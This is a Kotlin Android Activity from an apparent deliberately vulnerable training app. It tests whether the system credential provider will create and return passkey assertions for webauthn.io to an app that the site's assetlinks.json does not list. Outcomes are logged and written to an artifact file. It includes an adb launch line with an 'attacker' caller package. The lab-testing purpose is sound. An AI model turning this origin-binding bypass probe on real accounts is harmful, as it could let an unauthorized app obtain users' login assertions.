package com.dvma

import android.app.Activity
import android.os.Bundle
import android.util.Log
import androidx.credentials.CreatePublicKeyCredentialRequest
import androidx.credentials.CredentialManager
import androidx.credentials.CredentialManagerCallback
import androidx.credentials.GetCredentialRequest
import androidx.credentials.GetCredentialResponse
import androidx.credentials.GetPublicKeyCredentialOption
import androidx.credentials.PublicKeyCredential
import androidx.credentials.exceptions.CreateCredentialException
import androidx.credentials.exceptions.GetCredentialException
import java.io.File
import java.security.SecureRandom
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.Executors
import org.json.JSONArray
import org.json.JSONObject

/**
 * credential_provider_hardware_key_relay (s1m.fr Sept 2026): Android credential
 * provider hardware-key / assetlinks origin-binding bypass.
 *
 * FOR AUTHORIZED SECURITY-TRAINING USE ONLY.
 *
 * Runs the Jetpack CredentialManager create+get round-trip from an Activity
 * (not the application Context) so the system provider UI can attach to a real
 * window; the app-Context path can never surface that UI. The RP id defaults to
 * webauthn.io, whose real /.well-known/assetlinks.json does not list com.dvma,
 * so the origin boundary is externally verifiable. The provider's actual
 * outcome (success type or the concrete exception subtype) is recorded verbatim
 * rather than asserted.
 *
 * Completing a passkey needs user presence (device unlock / biometric) and, for
 * the hardware-key variant, a physical key tap; those gates are not
 * lab-auto-provisionable, so what we observe is the provider's decision around
 * them.
 *
 * Driveable from the shell:
 *   adb shell am start -n com.dvma/.CredentialRelayActivity \
 *     -a com.dvma.action.CREDENTIAL_RELAY \
 *     --es rp_id webauthn.io --es calling_package com.attacker.credpoc
 */
class CredentialRelayActivity : Activity() {

    private val executor = Executors.newSingleThreadExecutor()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val rpId = intent.getStringExtra("rp_id") ?: DEFAULT_RP_ID
        val callingPackage =
            intent.getStringExtra("calling_package") ?: DEFAULT_CALLER
        val userVerification = intent.getStringExtra("uv") ?: DEFAULT_UV
        val cm = CredentialManager.create(this)

        // An unlisted caller asking the provider to mint a passkey for an RP
        // that does not authorize it is the origin boundary under test.
        val createReq = buildCreateRequest(rpId, callingPackage, userVerification)
        cm.createCredentialAsync(
            this,
            createReq,
            null,
            executor,
            object : CredentialManagerCallback<
                androidx.credentials.CreateCredentialResponse,
                CreateCredentialException,> {
                override fun onResult(
                    result: androidx.credentials.CreateCredentialResponse,
                ) {
                    recordCreate(
                        rpId,
                        callingPackage,
                        userVerification,
                        cm,
                        "success:${result.type}",
                    )
                }

                override fun onError(e: CreateCredentialException) {
                    recordCreate(
                        rpId,
                        callingPackage,
                        userVerification,
                        cm,
                        "exception:${e.javaClass.simpleName}:${e.errorMessage}",
                    )
                }
            },
        )
    }

    /** Chains the get request after the create outcome so the whole create->get
     *  relay is one observed round-trip. */
    private fun recordCreate(
        rpId: String,
        callingPackage: String,
        userVerification: String,
        cm: CredentialManager,
        createOutcome: String,
    ) {
        // Record the create-leg outcome before issuing the async get request, so
        // a result survives even if the get leg is interrupted or the Activity
        // is torn down; finishWith() appends the full round-trip.
        val createEvidence = buildString {
            append("REAL on-device Credential Manager create leg (Activity context): ")
            append("rpId=$rpId; callingPackage=$callingPackage; ")
            append("userVerification=$userVerification; createOutcome=$createOutcome. ")
            if (createOutcome.startsWith("success")) {
                append(
                    "The provider minted a passkey for a caller the RP's " +
                        "assetlinks.json does not list; proceeding to the get " +
                        "leg to check whether it is relayed back.",
                )
            } else {
                append(
                    "The provider refused to create for the unlisted caller " +
                        "(origin binding enforced). Still issuing the get leg " +
                        "to record its outcome.",
                )
            }
        }
        recordDurable("cred-provider-create-leg", createEvidence)

        val getReq = buildGetRequest(rpId, userVerification)
        cm.getCredentialAsync(
            this,
            getReq,
            null,
            executor,
            object : CredentialManagerCallback<GetCredentialResponse, GetCredentialException> {
                override fun onResult(result: GetCredentialResponse) {
                    val cred = result.credential
                    val assertion = (cred as? PublicKeyCredential)?.authenticationResponseJson
                    finishWith(
                        rpId,
                        callingPackage,
                        userVerification,
                        createOutcome,
                        "success:${cred.type}",
                        assertion,
                    )
                }

                override fun onError(e: GetCredentialException) {
                    finishWith(
                        rpId,
                        callingPackage,
                        userVerification,
                        createOutcome,
                        "exception:${e.javaClass.simpleName}:${e.errorMessage}",
                        null,
                    )
                }
            },
        )
    }

    private fun finishWith(
        rpId: String,
        callingPackage: String,
        userVerification: String,
        createOutcome: String,
        getOutcome: String,
        assertionJson: String?,
    ) {
        // The actually-broken decision: did the provider hand this (unlisted)
        // caller an assertion for an RP that does not authorize it?
        val assertionIssued = getOutcome.startsWith("success")
        val uvNote = if (userVerification != "required") {
            " userVerification=$userVerification (relaxed for a lock-less " +
                "lab device), so any assertion carries uv=false, a weaker claim " +
                "than the NFC hardware-key case, which carries uv=true " +
                "automatically."
        } else {
            ""
        }
        val evidence = buildString {
            append("REAL on-device Credential Manager round-trip (Activity context): ")
            append("rpId=$rpId; callingPackage=$callingPackage; ")
            append("userVerification=$userVerification; ")
            append("createOutcome=$createOutcome; getOutcome=$getOutcome; ")
            if (assertionJson != null) {
                val trimmed =
                    if (assertionJson.length > 240) {
                        assertionJson.take(240) + "...(truncated)"
                    } else {
                        assertionJson
                    }
                append("assertionResponseJson=$trimmed; ")
            }
            append("providerIssuedAssertionToUnlistedCaller=$assertionIssued. ")
            if (assertionIssued) {
                append(
                    "The provider returned a WebAuthn assertion to a caller " +
                        "the RP's assetlinks.json does not list (origin-binding " +
                        "bypass, s1m.fr Sept 2026).",
                )
                append(uvNote)
            } else {
                append(
                    "The provider refused the unlisted caller (expected on a " +
                        "patched/correct provider). The outcome above is the " +
                        "on-device decision. Completing a passkey here also " +
                        "requires user presence (device unlock) and, for the " +
                        "hardware-key variant, a physical key tap.",
                )
                append(uvNote)
            }
        }
        recordDurable("cred-provider-origin-bypass-roundtrip", evidence)
        runCatching { executor.shutdownNow() }
        finish()
    }

    private fun buildCreateRequest(
        rpId: String,
        callingPackage: String,
        userVerification: String,
    ): CreatePublicKeyCredentialRequest {
        val challenge = randomB64Url(32)
        val userId = randomB64Url(16)
        val json = JSONObject().apply {
            put("challenge", challenge)
            put("rp", JSONObject().apply { put("id", rpId); put("name", rpId) })
            put(
                "user",
                JSONObject().apply {
                    put("id", userId)
                    put("name", callingPackage)
                    put("displayName", callingPackage)
                },
            )
            put(
                "pubKeyCredParams",
                JSONArray().apply {
                    put(JSONObject().apply { put("type", "public-key"); put("alg", -7) })
                    put(JSONObject().apply { put("type", "public-key"); put("alg", -257) })
                },
            )
            put("timeout", 60000)
            put(
                "authenticatorSelection",
                JSONObject().apply { put("userVerification", userVerification) },
            )
        }
        return CreatePublicKeyCredentialRequest(json.toString())
    }

    private fun buildGetRequest(
        rpId: String,
        userVerification: String,
    ): GetCredentialRequest {
        val json = JSONObject().apply {
            put("challenge", randomB64Url(32))
            put("timeout", 60000)
            put("rpId", rpId)
            put("userVerification", userVerification)
            put("allowCredentials", JSONArray())
        }
        return GetCredentialRequest(listOf(GetPublicKeyCredentialOption(json.toString())))
    }

    /**
     * Appends the outcome to the pullable artifact file
     * (getExternalFilesDir/dvma-artifacts/<key>.txt) and the in-memory
     * [EvidenceStore]. Writing the file from native means the cross-process `am
     * start` path and the verifier capture an outcome without the Flutter
     * round-trip. Timestamp format matches DvmaEvidence.record.
     */
    private fun recordDurable(tag: String, evidence: String) {
        EvidenceStore.record(KEY, evidence)
        Log.w(TAG, evidence)
        runCatching {
            val dir = File(getExternalFilesDir(null), "dvma-artifacts").apply { mkdirs() }
            val ts = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSSSSS", Locale.US).format(Date())
            File(dir, "$KEY.txt").appendText("$ts\t$tag\n$evidence\n\n")
        }
    }

    private fun randomB64Url(bytes: Int): String {
        val b = ByteArray(bytes).also { SecureRandom().nextBytes(it) }
        return android.util.Base64.encodeToString(
            b,
            android.util.Base64.URL_SAFE or android.util.Base64.NO_PADDING or
                android.util.Base64.NO_WRAP,
        )
    }

    companion object {
        const val KEY = "credential_provider_hardware_key_relay"
        // Build-time defaults (gradle -PdvmaCredRpId / -PdvmaCredCaller).
        // Only used when the Activity is launched WITHOUT rp_id/calling_package
        // extras (e.g. a bare `adb am start`); the in-app screen always passes
        // explicit values.
        val DEFAULT_RP_ID: String = BuildConfig.CRED_RP_ID
        val DEFAULT_CALLER: String = BuildConfig.CRED_CALLER
        val DEFAULT_UV: String = BuildConfig.CRED_UV
        private const val TAG = EvidenceStore.TAG
    }
}
